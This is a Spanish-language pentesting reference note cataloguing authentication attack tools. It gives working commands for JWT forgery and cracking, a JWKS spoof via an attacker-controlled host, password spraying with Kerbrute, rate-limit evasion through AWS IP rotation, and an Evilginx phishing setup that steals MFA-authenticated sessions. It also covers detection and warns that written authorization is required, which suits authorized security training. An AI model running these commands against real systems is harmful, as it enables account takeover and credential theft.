---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Authentication
  - Tipo/Arsenal
Descripción: "El instrumental de autenticación con el cómo: comandos reales, los flags que cambian el resultado y qué mirar en la salida de cada herramienta"
Fecha de actualización: 2026-12-29
Nota previa: "[[12 - Detección y telemetría en autenticación]]"
Nota siguiente: "[[14 - Playbook de autenticación]]"
Area: "[[Authentication.base|Authentication]]"
---

El instrumental que ataca la **lógica** de autenticación, los tokens y la sesión. Las herramientas de fuerza bruta pura (Hydra, Medusa, ffuf, hashcat) viven en su propio sub-tema: [[09 - Arsenal de herramientas para Brute Forcing]].

| Herramienta | Estado verificado (2026-12-17) |
| - | - |
| [`jwt_tool`](https://github.com/ticarpi/jwt_tool) | `v2.3.0`, push **may-2025** |
| [Autorize](https://github.com/Quitten/Autorize) | `1.8`, push **mar-2026** |
| [`nomore403`](https://github.com/devploit/nomore403) | `v2.0.1`, push **oct-2026** |
| [Evilginx](https://github.com/kgretzky/evilginx2) | `v3.3.0`, push **jun-2026** |
| [SAML Raider](https://github.com/CompassSecurity/SAMLRaider) | `v2.5.2`, push **feb-2026** |
| [Arjun](https://github.com/s0md3v/Arjun) | `2.2.7`, push **feb-2025** |
| [`changeme`](https://github.com/ztgrace/changeme) | `v1.2.3`, push **jul-2025** — <mark style="background: #FFB8EBA6;">vivo, al contrario de lo que suele decirse</mark> |
| [Kerbrute](https://github.com/ropnop/kerbrute) | `v1.0.3`, push **ago-2024** |
| [`fireprox`](https://github.com/ustayready/fireprox) | Sin release; último push **abr-2023** |

# `jwt_tool`: la navaja de los JWT

El tutorial a fondo de la herramienta está en [[00 - Introducción a jwt_tool y su configuración|Tools]]; aquí, su uso dentro de una auditoría de autenticación. Su valor no es decodificar —eso lo hace cualquiera— sino **ejecutar los ataques conocidos contra un endpoint vivo** y decir cuáles acepta.

## El flujo en tres pasos

```shell-session
# 1 · Reconocimiento: qué contiene y qué pinta tiene la firma
$ python3 jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...

# 2 · Playbook completo contra el endpoint real (el paso que de verdad importa)
$ python3 jwt_tool.py -t https://target.htb/api/me \
      -rc "session=eyJhbGciOi..." -rh "Authorization: Bearer eyJhbGciOi..." \
      -M at -cv "nombre-de-usuario-que-aparece-en-la-respuesta"

# 3 · El ataque concreto que el paso 2 marque como viable
$ python3 jwt_tool.py <token> -X a -t https://target.htb/api/me -rc "session=JWT_HERE"
```

<mark style="background: #FF5582A6;">`-cv` (*canary value*) es el flag que decide si el escaneo sirve de algo</mark>: es una cadena que aparece en la respuesta **solo** cuando el token fue aceptado (tu nombre de usuario, un fragmento de la página autenticada). Sin ella, la herramienta no distingue un `200` de éxito de un `200` que muestra la página de login, y reporta ruido.

## Los modos de escaneo (`-M`)

| Valor | Qué hace |
| - | - |
| `pb` | *Playbook audit*: la batería de comprobaciones estándar |
| `er` | Fuzz de los claims **existentes** para forzar errores (revela cómo valida el backend) |
| `cc` | Fuzz de claims comunes (`admin`, `role`, `isAdmin`…) |
| `at` | <mark style="background: #FFB86CA6;">*All Tests!* — el que se usa en una primera pasada</mark> |

## Los exploits (`-X`), uno por nota del sub-tema

| `-X` | Ataque | Nota |
| - | - | - |
| `a` | `alg:none` | [[02 - Ataques a la verificación de firma JWT\|02]] |
| `n` | Firma nula (*null signature*) | 02 |
| `b` | Contraseña **en blanco** aceptada como secreto de firma | [[03 - Ataque al secreto de firma JWT\|03]] |
| `k` | *Key confusion* RS256→HS256 (requiere la pública con `-pk`) | [[04 - Confusión de algoritmos JWT\|04]] |
| `s` | *Spoof* de JWKS (con `-ju` la URL de tu JWKS) | [[05 - Más ataques JWT - jku, kid y x5c\|05]] |
| `i` | Inyección de JWKS **inline** en la cabecera (`jwk`) | [[17 - JWT avanzado - inyección de jwk, JWE y psychic signatures\|17]] |
| `p` | <mark style="background: #FF5582A6;">*Psychic signature*: firma ECDSA con `r=s=0`</mark> (CVE-2022-21449) | 17 |

```shell-session
# Confusión de algoritmos: hace falta la clave pública del servidor
$ python3 jwt_tool.py <token> -X k -pk public.pem

# jku/jwk spoofing: sirves tu propio JWKS y el servidor firma contra él
$ python3 jwt_tool.py <token> -X s -ju https://attacker.htb/.well-known/jwks.json

# Crackear el secreto HMAC con diccionario
$ python3 jwt_tool.py <token> -C -d /usr/share/wordlists/rockyou.txt

# Manipular claims y re-firmar con el secreto ya conocido
$ python3 jwt_tool.py <token> -T -S hs256 -p "secreto_crackeado"
$ python3 jwt_tool.py <token> -I -pc role -pv admin -S hs256 -p "secreto"
```

Dos flags operativos que ahorran disgustos: <mark style="background: #FFB8EBA6;">`-rt` limita la tasa de peticiones</mark> (el modo `at` lanza decenas y satura un login), y `-np` desactiva el proxy configurado en `jwtconf.ini` cuando quieres ver el tráfico fuera de Burp. Para reproducir una petición compleja tal cual, `-r` acepta un fichero con la petición cruda exportada desde Burp, lo que evita reconstruir cabeceras a mano.

# `nomore403`: la matriz de bypass perimetral

La herramienta para el [[11 - Bypass en el perímetro - proxies, middleware y confusión de ruta|bypass de perímetro]]. Combina de forma sistemática variantes de ruta, cabeceras de confianza y métodos contra un endpoint que responde `401`/`403`.

```shell-session
# Escaneo básico: calibra solo contra rutas inexistentes y puntúa los resultados
$ ./nomore403 -u https://target.htb/admin

# Con sesión de bajo privilegio, para distinguir "sin auth" de "sin permisos"
$ ./nomore403 -u https://target.htb/admin/users -H "Cookie: session=usuario_normal" -v

# Solo las técnicas que te interesan, en vez de las ~30 completas
$ ./nomore403 -u https://target.htb/admin -k headers,absolute-uri,raw-desync

# Una lista de endpoints, por stdin; o una petición cruda de Burp
$ cat endpoints.txt | ./nomore403
$ ./nomore403 --request-file request.txt
```

Dos cosas que conviene saber antes de usarla, porque cambian cómo se lee la salida:

- <mark style="background: #FFB86CA6;">**Auto-calibra**</mark>: antes de atacar lanza peticiones a rutas inexistentes para aprender el comportamiento de error por defecto del objetivo, y puntúa los resultados contra esa línea base. Eso reduce muchísimo el falso positivo clásico del "`200` que en realidad es la página de login". Se puede endurecer con `--strict-calibrate` o desactivar con `--no-calibrate`.
- **Selecciona por técnica** con `-k`: la lista incluye `path-normalization`, `headers`, `forwarded-trust`, `method-override`, `hop-by-hop`, `double-encoding`, `unicode`, `absolute-uri`, `raw-desync`, `http-parser` y una veintena más. <mark style="background: #8000E1A6;">Lanzarlas todas son cientos de peticiones</mark>; contra un objetivo con WAF, acotar a tres o cuatro familias es la diferencia entre terminar el escaneo y que te bloqueen a mitad.

Para espaciar el tráfico, el flag es `--host-delay` (retardo entre objetivos del mismo host), no un limitador de tasa global. Y lo que hay que mirar en la salida es **cualquier código distinto del baseline calibrado**, no solo los `200`: un `302` a la página autenticada o un `500` con *stack trace* también son hallazgos.

# Autorize: la matriz de autorización, automatizada

Extensión de Burp que reenvía **cada** petición que pasa por el proxy con la sesión de un usuario de menor privilegio y compara las respuestas. Es la forma de encontrar bypass de autorización sin construir la matriz a mano.

El montaje, que es donde falla la gente:

1. Autenticarse como **usuario de bajo privilegio** y copiar sus cabeceras de sesión (`Cookie`, `Authorization`).
2. Pegarlas en el cuadro de texto de Autorize y pulsar *Autorize is off* → *on*.
3. Navegar la aplicación como **usuario privilegiado**.
4. Leer la columna de veredicto.

| Veredicto | Significa |
| - | - |
| `Bypassed!` | <mark style="background: #FF5582A6;">El usuario de bajo privilegio obtuvo la misma respuesta → bypass</mark> |
| `Enforced!` | La respuesta cambió → control correcto |
| `Is enforced??? (configuration required)` | Autorize no sabe decidir: hay que darle una cadena que identifique el rechazo |

<mark style="background: #FFB86CA6;">El tercer veredicto es el estado por defecto y la causa de que mucha gente dé la herramienta por inútil</mark>. Hay que configurar el *Enforcement Detector* con el texto que aparece en una respuesta denegada (`"Forbidden"`, `"No tiene permiso"`, o un código concreto). Hasta entonces, la columna no significa nada.

Para un control sistemático por roles, **AuthMatrix** cubre la variante explícita: defines usuarios × endpoints y marcas qué debería permitirse, y la extensión valida la matriz completa. Más laborioso de montar, mejor para el informe.

# Evilginx: el ataque que el MFA no para

Proxy inverso de *phishing* **adversary-in-the-middle**; el tutorial a fondo —phishlets, lures, y la detección desde el lado defensor— está en [[00 - Introducción a Evilginx y el modelo adversary-in-the-middle|su carpeta de Tools]]. No roba la contraseña: se sitúa entre la víctima y el sitio real, deja que el login y el MFA se completen de verdad, y captura la **cookie de sesión ya autenticada**. <mark style="background: #FF5582A6;">Contra eso, un TOTP o un SMS no sirven de nada: el segundo factor se consume legítimamente y el atacante se queda con el resultado</mark>.

```shell-session
$ evilginx -p ./phishlets
: config domain target-login.htb
: config ipv4 203.0.113.10
: phishlets hostname o365 login.target-login.htb
: phishlets enable o365
: lures create o365
: lures get-url 0
```

Los conceptos del dominio propio de la herramienta:

| Término | Qué es |
| - | - |
| **Phishlet** | Fichero YAML que describe cómo proxyear un sitio concreto: dominios, qué cookies capturar, qué parámetros son credenciales |
| **Lure** | Una URL de cebo generada para una campaña; cada una registra sus sesiones por separado |
| **Session** | Lo capturado: usuario, contraseña y, lo importante, los `tokens` de sesión listos para importar en un navegador |

> [!danger]+ Esto es infraestructura de phishing operativa
> <mark style="background: #FF5582A6;">Evilginx no es una herramienta de prueba: es un servidor de phishing funcional</mark>. Levantarlo requiere un dominio, DNS apuntando a tu IP y un certificado válido, y usarlo contra personas reales exige **autorización escrita y explícita** que cubra ingeniería social, con lista de objetivos acordada y ventana definida. Fuera de ese marco es un delito, no un test. En un engagement legítimo, la regla práctica es no capturar nunca credenciales que no necesites para demostrar el acceso, y destruir las sesiones capturadas al cerrar el informe.
>
> La contramedida que sí lo frena es [[19 - WebAuthn, passkeys y MFA moderno|WebAuthn/passkeys]]: la firma va atada al origen, así que un proxy en otro dominio no puede retransmitirla. Es el argumento técnico más fuerte para recomendar passkeys en un informe.

# Enumeración y parámetros

```shell-session
# Usuarios de WordPress por tres vías a la vez
$ wpscan --url https://target.htb --enumerate u --api-token <token>

# Parámetros ocultos que disparan un bypass (user_id, admin, debug, role)
$ arjun -u https://target.htb/api/profile -m GET -c 100 --stable
$ arjun -u https://target.htb/api/profile -m JSON -w params.txt --rate-limit 20
$ arjun -u https://target.htb/api/profile --passive          # wayback, commoncrawl y otx, sin tocar el objetivo

# Active Directory: enumeración y spraying sin disparar lockouts
$ kerbrute userenum -d target.htb --dc 10.10.10.5 usuarios.txt -t 3
$ kerbrute passwordspray -d target.htb --dc 10.10.10.5 usuarios.txt 'Otoño2026!'
```

Las dos merecen explicación, porque el flag que importa no es el obvio.

**Arjun** no prueba los parámetros de uno en uno: los envía **en lotes** y hace búsqueda binaria sobre el lote que produce una respuesta anómala. El tamaño por defecto es `-c 250` (y sube a 500 automáticamente si el método no es `GET`), lo que significa que una wordlist de 25.000 nombres son ~100 peticiones iniciales, no 25.000. Por eso funciona contra objetivos con rate limit — y por eso <mark style="background: #FFB8EBA6;">el lote grande da falsos negativos cuando el servidor trunca parámetros</mark>: si sospechas que es el caso, baja `-c`.

<mark style="background: #ADCCFFA6;">`--stable` fuerza un solo hilo</mark> (en el fuente: `if stable or delay: threads = 1`), igual que ocurre si pones cualquier `-d`. No hace reintentos ni validación extra —de eso se encarga la fase de confirmación, que corre siempre—: lo que compra es determinismo, que es lo que necesitas cuando las respuestas del objetivo varían entre ejecuciones y no sabes si el hallazgo es real o es concurrencia. Para limitar tasa tiene `--rate-limit` (por defecto 9999, o sea, sin límite efectivo).

**Kerbrute** `userenum` es seguro en un *engagement* por una razón concreta que la documentación explica: envía peticiones TGT **sin pre-autenticación**, y distingue por la respuesta del KDC — `PRINCIPAL UNKNOWN` significa que el usuario no existe; que el KDC pida pre-autenticación significa que sí. <mark style="background: #8000E1A6;">Como nunca llega a intentar un login, no genera fallos de autenticación y **no bloquea cuentas**</mark>.

> [!warning]+ "No bloquea" no es "no se ve"
> El propio README lo advierte: <mark style="background: #FF5582A6;">la enumeración genera el **evento de Windows 4768** si el log de Kerberos está activo</mark>. Es decir, es segura para la cuenta pero perfectamente visible para un SOC que vigile ese ID — y una ráfaga de 4768 contra usuarios inexistentes desde un solo origen es una firma difícil de confundir con otra cosa. Por defecto usa 10 hilos, que es mucho ruido junto; `-t` los baja.

# Tokens y sesión

| Pieza | Uso concreto |
| - | - |
| **Burp Sequencer** | Capturar ≥ 500 tokens de un endpoint que los emita y medir entropía. <mark style="background: #FFB86CA6;">Lo que hay que leer es el *effective entropy* en bits</mark>, no el veredicto de colores: por debajo de ~64 bits, el token es material de informe |
| **CyberChef** | Decodificar y re-forjar: `From Base64` → `Magic` encuentra la codificación sola. Imprescindible para tokens que anidan `base64(hex(json))` |
| **Burp Collaborator** / `interactsh` | Recibir la fuga del token por `Referer` y el callback del [[07 - Reset de contraseña vulnerable\|host header poisoning]] |
| **Turbo Intruder** | *Single-packet attack* para las [[04 - Fuerza bruta de códigos 2FA y MFA\|race conditions]] de OTP y anti-lockout |
| `fireprox` | Rotación de IP vía API Gateway de AWS para evadir el *rate limit*. <mark style="background: #FFB8EBA6;">Sin release y sin commits desde abr-2023</mark>: funciona, pero revisa que la API de AWS no haya cambiado antes de confiar en él |

```shell-session
# fireprox: crear un proxy que rota la IP de origen en cada petición
$ python3 fire.py --access_key AK... --secret_access_key ... \
      --region us-east-1 --command create --url https://target.htb
# → devuelve un endpoint de API Gateway que usas como host en ffuf/Hydra
```

# Credenciales por defecto

```shell-session
# nuclei es hoy la opción primaria
$ nuclei -u https://target.htb -tags default-login -silent
$ nuclei -l hosts.txt -tags default-login,exposure -rl 50

# changeme: sigue vivo (v1.2.3, jul-2025) y cubre protocolos que nuclei no
$ changeme --protocols http,ssh,mssql 10.10.10.0/24
```

# Flujo de referencia

```text
Mapear flujos (login · registro · reset · 2FA · sesión · SSO)
   ↓
Enum de usuarios (ffuf/wpscan/Kerbrute) → ¿hay oráculo de existencia?
   ↓
Default creds (nuclei -tags default-login) ← dos minutos, a veces cierra el test
   ↓
Protecciones: ¿rate limit / CAPTCHA / lockout? → nota 05 y fireprox
   ↓
Lógica: reset (Repeater + Collaborator) · 2FA (Turbo Intruder) · parámetros (Arjun)
   ↓
Tokens: Sequencer (entropía) · jwt_tool -M at (si es JWT) · SAML Raider (si es SAML)
   ↓
Autorización: Autorize con Enforcement Detector configurado
   ↓
Perímetro: nomore403 sobre cada endpoint que dé 401/403
   ↓
¿MFA fuerte y todo lo demás correcto? → el vector que queda es el robo de sesión (Evilginx)
```

<mark style="background: #8000E1A6;">El tercer paso es el de mejor relación coste/resultado de toda la lista</mark>, y el penúltimo es el que más veces se olvida: un endpoint que responde `403` se da por cerrado sin probar las siete cabeceras de confianza que lo abrirían.

> [!info]+ Fuentes
> - Estado de mantenimiento verificado contra la API de GitHub (`pushed_at` y `releases/latest`) el 2026-12-17.
> - Flags y modos de `jwt_tool` leídos de `jwt_tool.py` en `master` (los textos de `-M` y `-X` son los del propio `argparse`).
> - [Autorize](https://github.com/Quitten/Autorize) · [AuthMatrix](https://github.com/PortSwigger/auth-matrix) · [nomore403](https://github.com/devploit/nomore403) · [Evilginx](https://github.com/kgretzky/evilginx2) · [Arjun](https://github.com/s0md3v/Arjun) (el comportamiento de `--stable` y los tamaños de lote, leídos de `arjun/__main__.py`) · [Kerbrute](https://github.com/ropnop/kerbrute) (el mecanismo de `userenum` y el evento 4768, de su README) · [changeme](https://github.com/ztgrace/changeme) · [fireprox](https://github.com/ustayready/fireprox)
> - [Burp Sequencer](https://portswigger.net/burp/documentation/desktop/tools/sequencer) · [Turbo Intruder](https://github.com/PortSwigger/turbo-intruder) · [CyberChef](https://github.com/gchq/CyberChef)

> [!info]+ El procedimiento completo
> El orden de uso y el criterio de elección: [[14 - Playbook de autenticación]].
